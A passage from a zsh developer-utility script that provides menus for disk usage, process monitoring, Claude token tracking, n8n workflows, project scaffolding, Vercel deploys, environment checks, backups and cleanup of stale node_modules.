            echo "  ${GREEN}✓${NC}  ${name}  ${DIM}up to date${NC}"
            ok=$((ok + 1))
        else
            echo "  ${GREEN}↓${NC}  ${name}  ${GREEN}updated${NC}"
            ok=$((ok + 1))
        fi
    done < <(find $DEV_PROJECTS -name ".git" -type d -maxdepth 4 2>/dev/null)
    echo ""
    echo "  ${BOLD}Summary:${NC} ${GREEN}${ok} ok${NC}  ${RED}${fail} failed${NC}  ${DIM}${skip} skipped${NC}"
    echo ""
}

# ───────────────────────────────────────────────
#  Network info menu
# ───────────────────────────────────────────────
menu_network() {
    clear
    cli_ip
    echo "  ${DIM}Press any key...${NC}"; read -rsk1
    menu_main
}

# ───────────────────────────────────────────────
#  Process monitor (mini htop)
# ───────────────────────────────────────────────
cli_top() {
    local _live_running=1
    tput civis
    trap 'tput cnorm; printf "\r\033[K"; echo ""; _live_running=0' INT TERM
    while [ "$_live_running" -eq 1 ]; do
        tput cup 0 0
        tput ed
        echo ""
        echo "  ${BOLD}${CYAN}Process Monitor${NC}  ${DIM}$(date '+%H:%M:%S')${NC}"
        echo "  ${DIM}─────────────────────────────────────────────────────────────────${NC}"
        echo ""
        echo "  ${BOLD}Top by CPU:${NC}"
        ps aux -r 2>/dev/null | head -11 | awk 'NR==1 {printf "  %-12s %5s %5s  %s\n", "USER", "%CPU", "%MEM", "COMMAND"} NR>1 {printf "  %-12s %5s %5s  %s\n", $1, $3, $4, $11}'
        echo ""
        echo "  ${BOLD}Top by Memory:${NC}"
        ps aux -m 2>/dev/null | head -6 | awk 'NR>1 {printf "  %-12s %5s %5s  %s\n", $1, $3, $4, $11}'
        echo ""
        echo "  ${DIM}Refreshing every 2s — press Ctrl+C to exit${NC}"
        sleep 2
    done
    tput cnorm
}

# ───────────────────────────────────────────────
#  Disk usage dashboard
# ───────────────────────────────────────────────
cli_disk() {
    _spin_start "scanning disk usage"

    # Run slow operations in parallel — a bare `wait` here would also wait
    # on the spinner job, which never exits (the screen would hang forever)
    local tmpdir=$(mktemp -d)
    local -a _jobs=()
    df -h / | awk 'NR==2 {printf "%s|%s|%s|%s", $2, $3, $4, $5}' > "$tmpdir/disk" & _jobs+=($!)
    du -sh $DEV_PROJECTS 2>/dev/null | awk '{print $1}' > "$tmpdir/proj" & _jobs+=($!)
    du -sh ~/.ollama/models 2>/dev/null | awk '{print $1}' > "$tmpdir/ollama" & _jobs+=($!)
    ( bc=$(brew --cache 2>/dev/null); [ -n "$bc" ] && du -sh "$bc" 2>/dev/null | awk '{print $1}' ) > "$tmpdir/brew" & _jobs+=($!)
    du -sh ~/Library/Caches/pip 2>/dev/null | awk '{print $1}' > "$tmpdir/pip" & _jobs+=($!)
    # -prune so a match isn't descended into: nested node_modules (depth 4) are
    # already counted inside their parent's du, so without prune the total and
    # dir count double-count.
    find $DEV_PROJECTS -maxdepth 4 -name "node_modules" -type d -prune -exec du -sk {} + 2>/dev/null | awk '{count++; sum+=$1} END {if(sum>1048576) printf "%.1fG|%d", sum/1048576, count; else if(sum>1024) printf "%.0fM|%d", sum/1024, count; else printf "%dK|%d", sum, count}' > "$tmpdir/nm" & _jobs+=($!)
    if pgrep -x "com.docker.backend" >/dev/null 2>&1; then
        # Bound it: a wedged daemon makes `docker system df` block forever, and a
        # bare `wait` below would hang the whole dashboard behind the spinner.
        ( _bounded_out 8 docker system df && print -r -- "$REPLY" ) > "$tmpdir/docker" 2>/dev/null & _jobs+=($!)
    fi
    wait ${_jobs[@]} 2>/dev/null

    _spin_stop

    # Read results
    local disk_info=$(cat "$tmpdir/disk" 2>/dev/null)
    local disk_total=$(echo "$disk_info" | cut -d'|' -f1)
    local disk_used=$(echo "$disk_info" | cut -d'|' -f2)
    local disk_free=$(echo "$disk_info" | cut -d'|' -f3)
    local disk_pct=$(echo "$disk_info" | cut -d'|' -f4)
    local proj_size=$(cat "$tmpdir/proj" 2>/dev/null)
    local ollama_size=$(cat "$tmpdir/ollama" 2>/dev/null)
    local brew_cache=$(cat "$tmpdir/brew" 2>/dev/null)
    local pip_cache_size=$(cat "$tmpdir/pip" 2>/dev/null)
    local nm_info=$(cat "$tmpdir/nm" 2>/dev/null)
    local nm_size=$(echo "$nm_info" | cut -d'|' -f1)
    local nm_count=$(echo "$nm_info" | cut -d'|' -f2)

    echo ""
    echo "  ${BOLD}${CYAN}Disk Usage Dashboard${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"
    echo "  ${BOLD}System Disk${NC}    ${disk_used} used / ${disk_total}  Free: ${disk_free}  (${disk_pct})"
    echo ""
    echo "  ${BOLD}$DEV_PROJECTS${NC}     ${proj_size:-?}"
    echo "  ${BOLD}node_modules${NC}   ${nm_size:-0}  ${DIM}(${nm_count:-0} dirs)${NC}"
    echo "  ${BOLD}Ollama Models${NC}  ${ollama_size:-not found}"

    if [ -s "$tmpdir/docker" ]; then
        echo ""
        echo "  ${BOLD}Docker:${NC}"
        sed 's/^/    /' "$tmpdir/docker"
    else
        echo ""
        echo "  ${BOLD}Docker${NC}         ${DIM}not running${NC}"
    fi

    echo ""
    echo "  ${BOLD}Brew Cache${NC}     ${brew_cache:-unknown}"
    echo "  ${BOLD}Pip Cache${NC}      ${pip_cache_size:-unknown}"
    echo ""

    rm -rf "$tmpdir"
}

# ───────────────────────────────────────────────
#  Claude Code tokens — wrapper over cctok, which sums the usage blocks
#  in ~/.claude/projects transcripts (cache: ~/.claude/token-usage)
# ───────────────────────────────────────────────
_CCTOK="${commands[cctok]:-$HOME/.local/bin/cctok}"
# not linked (only `./install.sh dev` was run, or dev was started as `orchard dev`):
# use the copy that ships next to this script
[ -x "$_CCTOK" ] || _CCTOK="$DEV_SCRIPT_DIR/../cctok/cctok"

cli_tokens() {
    if [ ! -x "$_CCTOK" ]; then
        echo ""; echo "  ${RED}cctok not found${NC} ${DIM}(expected at ~/.local/bin/cctok)${NC}"; echo ""
        return 1
    fi
    local -a args
    case "$1" in
        ""|all)              args=(tree) ;;
        tree)                args=(tree "${@:2}") ;;
        today|[0-9]*[mhdw])  args=(tree --since "$1") ;;
        list|flat)           args=(projects "${@:2}") ;;
        *)                   args=("$@") ;;
    esac
    echo ""
    # indent like the rest of dev; keep colors when dev itself is colored
    local rc
    if [ -n "$NC" ]; then FORCE_COLOR=1 "$_CCTOK" "${args[@]}" | sed 's/^/  /'; rc=${pipestatus[1]}
    else "$_CCTOK" "${args[@]}" | sed 's/^/  /'; rc=${pipestatus[1]}; fi
    echo ""
    return $rc
}

_tokens_page() {
    clear; cli_tokens "$@"
    echo "  ${DIM}Press any key...${NC}"; read -rsk1
    _cache_clear mm_tokens
    menu_tokens
}

# Per-folder totals for the Projects menus: _tok_load once per render,
# then _tok_badge <dir> → REPLY ("" when the folder has no Claude usage)
typeset -gA _TOK
_tok_load() {
    _TOK=()
    [ -x "$_CCTOK" ] || return
    _cached tok_folders 60 "${(q)_CCTOK} folders --cached"
    local p v
    while IFS=$'\t' read -r p v; do [ -n "$p" ] && _TOK[$p]="$v"; done <<< "$REPLY"
}
_tok_badge() {
    local v="${_TOK[${1%/}]}"
    REPLY=""
    [ -n "$v" ] && REPLY="  ${DIM}·${NC} ${YELLOW}${v}${NC} ${DIM}tok${NC}"
}

menu_tokens() {
    _cached mm_tokens 60 "${(q)_CCTOK} summary --cached"
    local labels="Folder tree|Today|Last 7 days|Flat list|Sessions|Live now|Limit hits|Ended sessions"
    local hints="${DIM}Every folder, subfolders rolled into parents${NC}|"
    hints+="${DIM}Folder tree, since midnight${NC}|"
    hints+="${DIM}Folder tree, last 7 days${NC}|"
    hints+="${DIM}One row per project · input / cache / output split${NC}|"
    hints+="${DIM}Recent sessions · length · subagents · status${NC}|"
    hints+="${DIM}Sessions active in the last 15 min${NC}|"
    hints+="${DIM}Each session/weekly limit + tokens burned before it${NC}|"
    hints+="${DIM}Sessions as they ended (exit / clear / logout)${NC}"

    menu "🪙 Claude Tokens  ${DIM}${REPLY}${NC}" "$labels" "$hints"

    case $SELECTED in
        1) _tokens_page ;;
        2) _tokens_page today ;;
        3) _tokens_page 7d ;;
        4) _tokens_page list ;;
        5) _tokens_page sessions -n 30 ;;
        6) _tokens_page now ;;
        7) _tokens_page limits ;;
        8) _tokens_page log ;;
        q) menu_main ;;
    esac
}

menu_disk() {
    clear
    cli_disk
    echo "  ${DIM}Press any key...${NC}"; read -rsk1
    menu_main
}

# ───────────────────────────────────────────────
#  N8N Workflows
# ───────────────────────────────────────────────
menu_n8n() {
    _menu_loading "🔄 n8n"
    _svc_refresh
    if [ "${_SVC_STATE[n8n]:-off}" = "off" ]; then
        _spin_stop
        clear; echo ""
        echo "  ${RED}●${NC} n8n is not running"
        echo "  ${DIM}Start with: dev start n8n${NC}"
        echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
        menu_main
        return
    fi

    # n8n's port comes from its service config (fallback to the default 5678),
    # so a reconfigured n8n port flows through this whole menu.
    local n8n_url="http://localhost:${SVC_PORTS[$(_svc_index n8n)]:-5678}"

    # Try to fetch workflows from n8n API (cached so back/forward is snappy)
    _cached n8n_wf 10 "curl -s --connect-timeout 3 ${n8n_url}/api/v1/workflows"
    local workflows="$REPLY"

    if [ -z "$workflows" ] || echo "$workflows" | grep -q "Unauthorized\|error"; then
        # Might need API key — basic menu without the workflow list
        local labels="Open in Browser|View Logs|Restart"
        local hints="${CYAN}${n8n_url}${NC}|${DIM}View n8n container logs${NC}|${YELLOW}Restart n8n${NC}"

        menu "🔄 n8n ${GREEN}●${NC}  ${DIM}(API requires auth — manage in browser)${NC}" "$labels" "$hints"

        case $SELECTED in
            1) open "${n8n_url}" 2>/dev/null; menu_n8n ;;
            2) clear; cli_logs n8n; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_n8n ;;
            3) clear; echo ""; restart_service n8n; _svc_refresh force; _cache_clear n8n_wf; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_n8n ;;
            q) menu_main ;;
        esac
        return
    fi

    local wf_count=$(echo "$workflows" | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d.get('data',[])))" 2>/dev/null)

    local labels="List Workflows|Open in Browser|View Logs|Restart"
    local hints="${CYAN}${wf_count:-0}${NC} workflows  ${DIM}active / inactive${NC}|${CYAN}${n8n_url}${NC}|${DIM}View n8n container logs${NC}|${YELLOW}Restart n8n${NC}"

    menu "🔄 n8n  ${DIM}(${wf_count:-0} workflows)${NC}" "$labels" "$hints"

    case $SELECTED in
        1) # List workflows (shown on its own screen — menu() clears whatever
           # is printed before it, so pre-printing the list was invisible)
            clear; echo ""
            echo "  ${BOLD}${CYAN}n8n Workflows${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            echo "$workflows" | python3 -c "
import sys, json
d = json.load(sys.stdin)
for wf in d.get('data', []):
    active = '\033[0;32m● active\033[0m' if wf.get('active') else '\033[2m○ inactive\033[0m'
    print(f\"  {wf.get('name','')}  {active}\")
" 2>/dev/null
            echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
            menu_n8n
            ;;
        2) open "${n8n_url}" 2>/dev/null; menu_n8n ;;
        3) clear; cli_logs n8n; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_n8n ;;
        4) clear; echo ""; restart_service n8n; _svc_refresh force; _cache_clear n8n_wf; echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_n8n ;;
        q) menu_main ;;
    esac
}

# ───────────────────────────────────────────────
#  Init new project
# ───────────────────────────────────────────────
cli_init() {
    local template="$1" name="$2"
    if [ -z "$template" ]; then
        echo ""
        echo "  ${BOLD}${CYAN}dev init${NC} — scaffold a new project"
        echo "  ${DIM}─────────────────────────────────────${NC}"
        echo ""
        echo "  ${GREEN}dev init next <name>${NC}        Next.js app"
        echo "  ${GREEN}dev init fastapi <name>${NC}     FastAPI + venv"
        echo "  ${GREEN}dev init express <name>${NC}     Express.js app"
        echo "  ${GREEN}dev init flutter <name>${NC}     Flutter app"
        echo "  ${GREEN}dev init python <name>${NC}      Python + venv"
        echo ""
        return
    fi
    if [ -z "$name" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev init $template <project-name>"
        echo ""
        return
    fi

    local project_dir="$DEV_PROJECTS/$name"
    if [ -d "$project_dir" ]; then
        echo ""
        echo "  ${RED}Directory already exists:${NC} $project_dir"
        echo ""
        return 1
    fi

    echo ""
    echo "  ${YELLOW}Creating ${name} (${template})...${NC}"
    echo ""

    case $template in
        next)
            cd $DEV_PROJECTS && npx create-next-app@latest "$name"
            ;;
        fastapi)
            mkdir -p "$project_dir" && cd "$project_dir" || { echo "  ${RED}Cannot create $project_dir${NC}"; return 1; }
            python3 -m venv venv && source venv/bin/activate || { echo "  ${RED}venv creation failed${NC}"; return 1; }
            pip install fastapi uvicorn > /dev/null 2>&1
            cat > main.py << 'PYEOF'
from fastapi import FastAPI

app = FastAPI()

@app.get("/")
def read_root():
    return {"message": "Hello World"}

if __name__ == "__main__":
    import uvicorn
    uvicorn.run("main:app", host="0.0.0.0", port=8000, reload=True)
PYEOF
            echo "python3 main.py" > .devrun
            git init > /dev/null 2>&1
            echo "venv/" > .gitignore
            echo "__pycache__/" >> .gitignore
            git add -A && git commit -m "Initial commit" > /dev/null 2>&1
            echo "  ${GREEN}Created FastAPI project${NC}"
            echo "  ${DIM}cd $DEV_PROJECTS/${name} && source venv/bin/activate${NC}"
            ;;
        express)
            # Guard every step: without `[ -d "$project_dir" ]` after the
            # generator, a failed/aborted npx leaves cwd at $DEV_PROJECTS and the
            # following git init + add -A would turn ~/projects into a repo and
            # truncate its .gitignore.
            cd $DEV_PROJECTS && npx express-generator "$name" --no-view || { echo "  ${RED}express-generator failed${NC}"; return 1; }
            [ -d "$project_dir" ] && cd "$project_dir" || { echo "  ${RED}$project_dir was not created${NC}"; return 1; }
            npm install
            git init > /dev/null 2>&1
            echo "node_modules/" > .gitignore
            git add -A && git commit -m "Initial commit" > /dev/null 2>&1
            echo "  ${GREEN}Created Express project${NC}"
            ;;
        flutter)
            cd $DEV_PROJECTS && flutter create "$name" || { echo "  ${RED}flutter create failed${NC}"; return 1; }
            [ -d "$project_dir" ] && cd "$project_dir" || { echo "  ${RED}$project_dir was not created${NC}"; return 1; }
            git init > /dev/null 2>&1
            git add -A && git commit -m "Initial commit" > /dev/null 2>&1
            echo "  ${GREEN}Created Flutter project${NC}"
            ;;
        python)
            mkdir -p "$project_dir" && cd "$project_dir" || { echo "  ${RED}Cannot create $project_dir${NC}"; return 1; }
            python3 -m venv venv || { echo "  ${RED}venv creation failed${NC}"; return 1; }
            cat > main.py << 'PYEOF'
def main():
    print("Hello World")

if __name__ == "__main__":
    main()
PYEOF
            echo "python3 main.py" > .devrun
            git init > /dev/null 2>&1
            echo "venv/" > .gitignore
            echo "__pycache__/" >> .gitignore
            git add -A && git commit -m "Initial commit" > /dev/null 2>&1
            echo "  ${GREEN}Created Python project${NC}"
            echo "  ${DIM}cd $DEV_PROJECTS/${name} && source venv/bin/activate${NC}"
            ;;
        *)
            echo "  ${RED}Unknown template:${NC} $template"
            echo "  ${DIM}Available: next, fastapi, express, flutter, python${NC}"
            return 1
            ;;
    esac
    echo ""
}

# ───────────────────────────────────────────────
#  Deploy to Vercel
# ───────────────────────────────────────────────
cli_deploy() {
    local mode="$1"  # "prod" or empty for preview
    local dir=$(pwd)

    # Check if vercel is installed
    if ! command -v vercel &>/dev/null; then
        echo ""
        echo "  ${RED}Vercel CLI not found${NC}"
        echo "  ${DIM}Install with: npm i -g vercel${NC}"
        echo ""
        return
    fi

    echo ""
    echo "  ${BOLD}${CYAN}Deploying $(basename "$dir")${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"

    # Run vercel attached to the terminal — piping through sed makes stdout a
    # non-TTY, which disables vercel's interactive link/setup prompts (a
    # first-time deploy then fails or appears to hang) and hides the real exit
    # status (sed's is always 0). Propagate vercel's status so failures surface.
    local rc
    if [ "$mode" = "prod" ] || [ "$mode" = "--prod" ]; then
        echo "  ${YELLOW}Deploying to production...${NC}"
        echo ""
        vercel --prod; rc=$?
    else
        echo "  ${YELLOW}Deploying preview...${NC}"
        echo "  ${DIM}Use 'dev deploy prod' for production${NC}"
        echo ""
        vercel; rc=$?
    fi
    echo ""
    if [ $rc -ne 0 ]; then
        echo "  ${RED}Deploy failed (exit ${rc})${NC}"
        echo ""
        return $rc
    fi
}

# ───────────────────────────────────────────────
#  Environment manager
# ───────────────────────────────────────────────
cli_env() {
    local subcmd="$1" version="$2"

    if [ -z "$subcmd" ]; then
        echo ""
        echo "  ${BOLD}${CYAN}Dev Environment${NC}"
        echo "  ${DIM}─────────────────────────────────────${NC}"

        # Python
        local py_ver=$(python3 --version 2>/dev/null | awk '{print $2}')
        local pyenv_ver=$(pyenv version-name 2>/dev/null)
        echo "  ${BOLD}Python${NC}    ${py_ver}  ${DIM}(pyenv: ${pyenv_ver:-system})${NC}"

        # Available Python versions
        local py_versions=$(pyenv versions --bare 2>/dev/null | head -5 | tr '\n' ', ' | sed 's/,$//')
        [ -n "$py_versions" ] && echo "  ${DIM}          installed: ${py_versions}${NC}"

        # Node
        local node_ver=$(node --version 2>/dev/null)
        echo "  ${BOLD}Node${NC}      ${node_ver}"

        # npm
        local npm_ver=$(npm --version 2>/dev/null)
        echo "  ${BOLD}npm${NC}       ${npm_ver}"

        # Dart/Flutter
        local dart_ver=$(dart --version 2>/dev/null | awk '{print $4}')
        [ -n "$dart_ver" ] && echo "  ${BOLD}Dart${NC}      ${dart_ver}"
        local flutter_ver=$(flutter --version 2>/dev/null | head -1 | awk '{print $2}')
        [ -n "$flutter_ver" ] && echo "  ${BOLD}Flutter${NC}   ${flutter_ver}"

        echo ""
        echo "  ${DIM}Switch: dev env python <version>${NC}"
        echo ""
        return
    fi

    case $subcmd in
        python)
            if [ -z "$version" ]; then
                echo ""
                echo "  ${BOLD}Available Python versions:${NC}"
                pyenv versions 2>/dev/null | sed 's/^/  /'
                echo ""
                echo "  ${DIM}Usage: dev env python 3.12.0${NC}"
                echo ""
                return
            fi
            echo ""
            echo "  ${YELLOW}Switching to Python ${version}...${NC}"
            # Capture status directly (a pipe would report sed's success and we'd
            # then falsely claim the switch worked with the unchanged interpreter).
            local _pyout _pyrc
            _pyout=$(pyenv local "$version" 2>&1); _pyrc=$?
            [ -n "$_pyout" ] && echo "$_pyout" | sed 's/^/  /'
            if [ $_pyrc -eq 0 ]; then
                echo "  ${GREEN}Now using:${NC} $(python3 --version 2>/dev/null)"
            else
                echo "  ${RED}Failed — is ${version} installed?${NC}  ${DIM}pyenv install ${version}${NC}"
                echo ""
                return 1
            fi
            echo ""
            ;;
        node)
            echo ""
            echo "  ${DIM}Node version is managed by the system.${NC}"
            echo "  ${DIM}Current: $(node --version 2>/dev/null)${NC}"
            echo ""
            ;;
        *)
            echo ""
            echo "  ${RED}Unknown:${NC} $subcmd"
            echo "  ${DIM}Available: python, node${NC}"
            echo ""
            ;;
    esac
}

# ───────────────────────────────────────────────
#  Doctor — health check
# ───────────────────────────────────────────────
cli_doctor() {
    _spin_start "checking tools"
    # Bounded parallel service probe (a wedged docker can't hang the report)
    _svc_refresh force

    # Run all version checks in parallel, write results to temp file
    local tmpdir=$(mktemp -d)
    local tools=(
        "Languages|Node.js|node"
        "Languages|Python|python3"
        "Languages|Dart|dart"
        "Languages|Flutter|flutter"
        "Languages|Deno|deno"
        "Package Managers|npm|npm"
        "Package Managers|pip|pip3"
        "Package Managers|Homebrew|brew"
        "Package Managers|pyenv|pyenv"
        "Tools|Git|git"
        "Tools|GitHub CLI|gh"
        "Tools|Docker|docker"
        "Tools|Vercel|vercel"
        "Tools|AWS CLI|aws"
        "Tools|Azure CLI|az"
        "AI & Data|Ollama|ollama"
        "AI & Data|JupyterLab|jupyter"
        "AI & Data|ffmpeg|ffmpeg"
        "Security|nmap|nmap"
        "Security|sqlmap|sqlmap"
        "Security|hydra|hydra"
        "Security|gobuster|gobuster"
        "Networking|ngrok|ngrok"
        "Networking|Tailscale|tailscale"
    )

    local i=0
    local -a _jobs=()
    for entry in "${tools[@]}"; do
        local cat=$(echo "$entry" | cut -d'|' -f1)
        local name=$(echo "$entry" | cut -d'|' -f2)
        local cmd=$(echo "$entry" | cut -d'|' -f3)
        (
            if command -v "$cmd" &>/dev/null; then
                local ver=$($cmd --version 2>&1 | grep -oE '[0-9]+\.[0-9]+[.0-9]*' | head -1)
                echo "ok|${cat}|${name}|${ver}" > "$tmpdir/$i"
            else
                echo "miss|${cat}|${name}|" > "$tmpdir/$i"
            fi
        ) & _jobs+=($!)
        i=$((i + 1))
    done
    # Wait only on the check jobs — a bare `wait` would block on the spinner
    wait ${_jobs[@]} 2>/dev/null

    _spin_stop

    echo ""
    echo "  ${BOLD}${CYAN}Dev Doctor${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"

    local ok=0 miss=0 last_cat=""
    for j in $(seq 0 $((i - 1))); do
        [ ! -f "$tmpdir/$j" ] && continue
        local line=$(cat "$tmpdir/$j")
        local chk_status=$(echo "$line" | cut -d'|' -f1)
        local cat=$(echo "$line" | cut -d'|' -f2)
        local name=$(echo "$line" | cut -d'|' -f3)
        local ver=$(echo "$line" | cut -d'|' -f4)

        if [ "$cat" != "$last_cat" ]; then
            echo ""
            echo "  ${BOLD}${cat}${NC}"
            last_cat="$cat"
        fi

        if [ "$chk_status" = "ok" ]; then
            echo "  ${GREEN}✓${NC}  ${name}  ${DIM}${ver}${NC}"
            ok=$((ok + 1))
        else
            echo "  ${RED}✗${NC}  ${name}  ${RED}not found${NC}"
            miss=$((miss + 1))
        fi
    done

    echo ""
    echo "  ${BOLD}Services${NC}"
    for i in {1..${#SVC_NAMES[@]}}; do
        local sname="${SVC_NAMES[$i]}"
        local sst="${_SVC_STATE[$sname]:-off}"
        echo "  $(dot $sst)  ${sname}  ${DIM}${sst}${NC}"
    done

    echo ""
    echo "  ${DIM}─────────────────────────────────────────────${NC}"
    echo "  ${BOLD}Result:${NC} ${GREEN}${ok} ok${NC}  ${RED}${miss} missing${NC}"
    echo ""

    rm -rf "$tmpdir"
}

# ───────────────────────────────────────────────
#  Backup
# ───────────────────────────────────────────────
cli_backup() {
    local backup_dir="$DEV_BACKUPS"
    local date_str=$(date '+%Y-%m-%d')
    local backup_file="${backup_dir}/backup-${date_str}.json"

    mkdir -p "$backup_dir"

    echo ""
    echo "  ${BOLD}${CYAN}Dev Backup${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    echo "  ${YELLOW}Creating snapshot...${NC}"

    if python3 - "$backup_file" "$date_str" "$DEV_DEVTOOLS" <<'PYEOF'
import json, subprocess, os, sys, tempfile

backup_file, date_str, dt_path = sys.argv[1], sys.argv[2], sys.argv[3]

def run(cmd):
    try:
        return subprocess.check_output(cmd, shell=True, stderr=subprocess.DEVNULL, timeout=30).decode().strip()
    except Exception:
        return ''

def lines(cmd):
    out = run(cmd)                       # call ONCE (was run twice per source)
    return out.split('\n') if out else []

backup = {
    'date': date_str,
    'system': {
        'node': run('node --version'),
        'python': run('python3 --version'),
        'npm': run('npm --version'),
        'pip': run('pip3 --version'),
    },
    'brew_packages': lines('brew list --formula --versions'),
    'pip_packages': [],
    'npm_global': [],
    'pyenv_versions': lines('pyenv versions --bare'),
    'ollama_models': lines('ollama list'),
}

# pip packages
pip_out = run('pip3 list --format json')
if pip_out:
    try:
        backup['pip_packages'] = json.loads(pip_out)
    except Exception:
        pass

# npm global
npm_out = run('npm list -g --depth=0 --json')
if npm_out:
    try:
        deps = json.loads(npm_out).get('dependencies', {})
        backup['npm_global'] = [{'name': k, 'version': v.get('version', '')} for k, v in deps.items()]
    except Exception:
        pass

# devtools.json — tolerate a malformed file instead of aborting the whole backup
if os.path.exists(dt_path):
    try:
        with open(dt_path) as f:
            backup['devtools'] = json.load(f)
    except Exception as e:
        backup['devtools_error'] = f'could not parse {dt_path}: {e}'

# Atomic write: tmp + os.replace so a Ctrl-C mid-dump can't destroy an existing
# same-day backup.
dirn = os.path.dirname(os.path.abspath(backup_file)) or '.'
fd, tmp = tempfile.mkstemp(dir=dirn, prefix='.backup-', suffix='.json')
try:
    with os.fdopen(fd, 'w') as f:
        json.dump(backup, f, indent=2)
    os.replace(tmp, backup_file)
except Exception:
    try: os.unlink(tmp)
    except OSError: pass
    raise

print(f'  Saved to: {backup_file}')
pkg_count = len(backup.get('brew_packages',[])) + len(backup.get('pip_packages',[])) + len(backup.get('npm_global',[]))
print(f'  Packages captured: {pkg_count}')
PYEOF
    then
        echo "  ${GREEN}Done!${NC}"
    else
        echo "  ${RED}Backup FAILED${NC}"
        echo ""
        return 1
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  Dirty — repos with uncommitted changes
# ───────────────────────────────────────────────
cli_dirty() {
    echo ""
    echo "  ${BOLD}${CYAN}Uncommitted Work${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"

    local dirty=0 clean=0 total=0

    while IFS= read -r gitdir; do
        local dir=$(dirname "$gitdir")
        local name=$(basename "$dir")
        total=$((total + 1))

        local branch=$(git -C "$dir" branch --show-current 2>/dev/null)
        local git_st=$(git -C "$dir" status --porcelain 2>/dev/null)
        local ahead=$(git -C "$dir" rev-list --count @{u}..HEAD 2>/dev/null | head -1 | tr -d '[:space:]')
        [ -z "$ahead" ] && ahead=0
        local stash_n=$(git -C "$dir" stash list 2>/dev/null | wc -l | tr -d ' ')

        if [ -n "$git_st" ] || [ "$ahead" -gt 0 ] 2>/dev/null || [ "$stash_n" -gt 0 ]; then
            dirty=$((dirty + 1))
            local mod=$(echo "$git_st" | grep -cE '^ ?[MADRCU]' 2>/dev/null)
            mod=${mod:-0}; mod=$(echo "$mod" | tr -d '[:space:]')
            # '^??' — in a basic regex '?' is literal; the old '^\?\?' is "optional
            # nothing" on macOS grep, matched every line, and reported the total
            # number of changed files as the untracked count.
            local unt=$(echo "$git_st" | grep -c '^??' 2>/dev/null)
            unt=${unt:-0}; unt=$(echo "$unt" | tr -d '[:space:]')

            printf "  ${RED}●${NC}  ${BOLD}%-22s${NC} ${DIM}${branch}${NC}" "$name"
            local detail=""
            [ "$mod" -gt 0 ] && detail+=" ${YELLOW}${mod} modified${NC}"
            [ "$unt" -gt 0 ] && detail+=" ${RED}${unt} untracked${NC}"
            [ "$ahead" -gt 0 ] 2>/dev/null && detail+=" ${CYAN}${ahead} to push${NC}"
            [ "$stash_n" -gt 0 ] && detail+=" ${DIM}${stash_n} stashed${NC}"
            echo "$detail"
        else
            clean=$((clean + 1))
        fi
    done < <(find $DEV_PROJECTS -name ".git" -type d -maxdepth 4 2>/dev/null)

    echo ""
    if [ "$dirty" -eq 0 ]; then
        echo "  ${GREEN}All ${total} repos are clean${NC}"
    else
        echo "  ${RED}${dirty}${NC} dirty  ${GREEN}${clean}${NC} clean  ${DIM}(${total} total)${NC}"
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  Clean — reclaim disk space
# ───────────────────────────────────────────────

# Days since a project was last touched. Prefers the last git commit;
# falls back to the project directory's mtime for non-git (or zero-commit)
# projects. Without the fallback, git failures left last_commit=0, making
# every non-git project look ~20000 days stale — and `dev clean -f` would
# then delete its node_modules.
_proj_age_days() {
    local proj="$1"
    local now=$(date +%s)
    # Take the MOST RECENT of last-commit time and the directory's own mtime —
    # a repo whose last upstream commit is months old but which was worked on
    # (or freshly cloned) today is NOT stale.
    local commit=$(git -C "$proj" log -1 --format=%ct 2>/dev/null)
    local dirmt=$(stat -f %m "$proj" 2>/dev/null)
    local ref=0
    [ -n "$commit" ] && [ "$commit" -gt "$ref" ] && ref=$commit
    [ -n "$dirmt" ] && [ "$dirmt" -gt "$ref" ] && ref=$dirmt
    [ "$ref" -eq 0 ] && ref=$now
    echo $(( (now - ref) / 86400 ))
}

# Is a node_modules dir genuinely safe to reclaim? Guards `dev clean -f` against
# deleting a freshly-installed or actively-used tree just because the repo's last
# COMMIT is old. Returns 0 (reclaimable) only when all hold:
#   • the node_modules dir itself hasn't been touched in 30+ days (no recent install)
#   • the repo has no uncommitted work (uncommitted = actively used)
#   • the project overall is untouched 30+ days
_nm_reclaimable() {
    local nmdir="$1"
    local proj=$(dirname "$nmdir")
    local now=$(date +%s)
    local nmref=$(stat -f %m "$nmdir" 2>/dev/null || echo $now)
    (( (now - nmref) / 86400 <= 30 )) && return 1
    if git -C "$proj" rev-parse --git-dir >/dev/null 2>&1; then
        [ -n "$(git -C "$proj" status --porcelain 2>/dev/null)" ] && return 1
    fi
    local age=$(_proj_age_days "$proj")
    [ "$age" -gt 30 ] 2>/dev/null || return 1
    return 0
}

cli_clean() {
    local mode="${1:-preview}"

    echo ""
    echo "  ${BOLD}${CYAN}Disk Cleanup${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"
    echo ""

    # Docker prune (dry-run estimate)
    if pgrep -x "com.docker.backend" >/dev/null 2>&1; then
        echo "  ${BOLD}Docker${NC}"
        docker system df 2>/dev/null | tail -n +2 | while IFS= read -r line; do
            echo "    $line"
        done
        echo ""
    fi

    # node_modules safe to reclaim (see _nm_reclaimable). -prune so nested
    # node_modules aren't listed/counted separately from their parent.
    echo "  ${BOLD}Stale node_modules${NC} ${DIM}(untouched 30+ days, no uncommitted work)${NC}"
    local stale_nm=0
    local stale_nm_kb=0
    while IFS= read -r nmdir; do
        [ -z "$nmdir" ] && continue
        local proj=$(dirname "$nmdir")
        if _nm_reclaimable "$nmdir"; then
            local age_days=$(_proj_age_days "$proj")
            local nm_kb=$(du -sk "$nmdir" 2>/dev/null | awk '{print $1}')
            local nm_hr=$(du -sh "$nmdir" 2>/dev/null | awk '{print $1}')
